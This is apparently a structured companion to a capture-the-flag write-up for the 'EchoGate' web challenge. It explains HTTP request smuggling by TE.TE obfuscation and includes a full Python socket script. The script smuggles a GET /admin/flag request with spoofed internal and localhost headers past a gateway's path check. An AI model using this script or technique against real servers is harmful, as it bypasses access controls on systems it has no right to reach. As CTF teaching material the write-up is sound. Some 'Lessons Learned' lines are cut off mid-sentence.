# EchoGate — HTTP Request Smuggling (TE.TE Obfuscation)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B973514134FF0875`
> Repository: Legeek117/battlectf2026_writeups
> Original path: writeups/web/echogate.md
> Source: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/web/echogate.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

EchoGate exposes a gateway that only allows /api/* paths. The only backend route is /api/echo, which echoes the POST body. Any other path returns 403 (Rejected by gateway) — meaning the gateway is path-checking every request before it reaches the backend. The intended solution is HTTP request smuggling via TE.TE obfuscation: send two Transfer-Encoding headers so the frontend and backend disagree on body framing. A smuggled second request on the keep-alive connection bypasses the gateway's path check entirely.

## Concept

1. Gateway side. The gateway sees two Transfer-Encoding headers: chunked then x. The token x is not a valid TE value, so the gateway treats the second TE header as a no-op. Since a Content-Length is also present, the gateway falls back to Content-Length semantics: it forwards exactly len(body) bytes to the backend. The gateway's path-check (/api/echo only) is applied to this request and passes — so the smuggled bytes inside the body are never inspected. 2. Backend side. The backend uses a stricter parser: it sees the first valid Transfer-Encoding: chunked and processes the body as chunked encoding. It reads: 5\r\nhello\r\n — a 5-byte chunk hello 0\r\n\r\n — terminating chunk hello is echoed

## Objective

Reproduce the documented solution for EchoGate — HTTP Request Smuggling (TE.TE Obfuscation) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import socket
import time

HOST = "{target_ip}"
PORT = 3005
UA = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
    "AppleWebKit/537.36 (KHTML, like Gecko) "
    "Chrome/{target_ip} Safari/537.36"
)

def main():
    time.sleep(15)
    smuggled = (
        f"GET /admin/flag HTTP/1.1\r\n"
        f"Host: {HOST}:{PORT}\r\n"
        f"User-Agent: {UA}\r\n"
        "X-Internal-Request: true\r\n"
        "X-Forwarded-For: 127.0.0.1\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode()

    body = b"5\r\nhello\r\n0\r\n\r\n" + smuggled
    request = (
        f"POST /api/echo HTTP/1.1\r\n"
        f"Host: {HOST}:{PORT}\r\n"
        f"User-Agent: {UA}\r\n"
        "Transfer-Encoding: chunked\r\n"
        "Transfer-Encoding: x\r\n"
        f"Content-Length: {len(body)}\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode() + body

    with socket.create_connection((HOST, PORT), timeout=15) as sock:
        sock.sendall(request)
        sock.settimeout(10)
        response = bytearray()
        try:
            while True:
                chunk = sock.recv(65536)
                if not chunk:
                    break
                response.extend(chunk)
        except socket.timeout:
            pass

    print(response.decode(errors="replace"))

if __name__ == "__main__":
    main()
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 12
Connection: keep-alive

echo: hello
HTTP/1.1 200 OK
Content-Type: text/plain; charset=utf-8
Content-Length: 38
Connection: keep-alive

<REDACTED_FLAG>

## Failed Approaches / Negative Results

- The "Ambiguous framing detected" message shows the gateway *does* have smuggling defenses, but only when the two TE headers are clearly conflicting duplicates. The bypass is to make one of the two TE values an invalid token so the gateway treats the second as a no-op (it strips/ignores invalid tokens) while the backend still parses the first chunked and processes the body chunk-by-chunk.

## Lessons Learned

- The "Ambiguous framing detected" defense only triggers when both TE
- The smuggled request path (/admin/flag) is not discoverable by the
- X-Internal-Request: true is the magic header the backend trusts when

## Source

- Repository: `Legeek117/battlectf2026_writeups`
- Path: `writeups/web/echogate.md`
- Commit: `22ceb19d52c85bcfcd4bdc0c2395ebe352178bad`
- URL: https://github.com/Legeek117/battlectf2026_writeups/blob/22ceb19d52c85bcfcd4bdc0c2395ebe352178bad/writeups/web/echogate.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
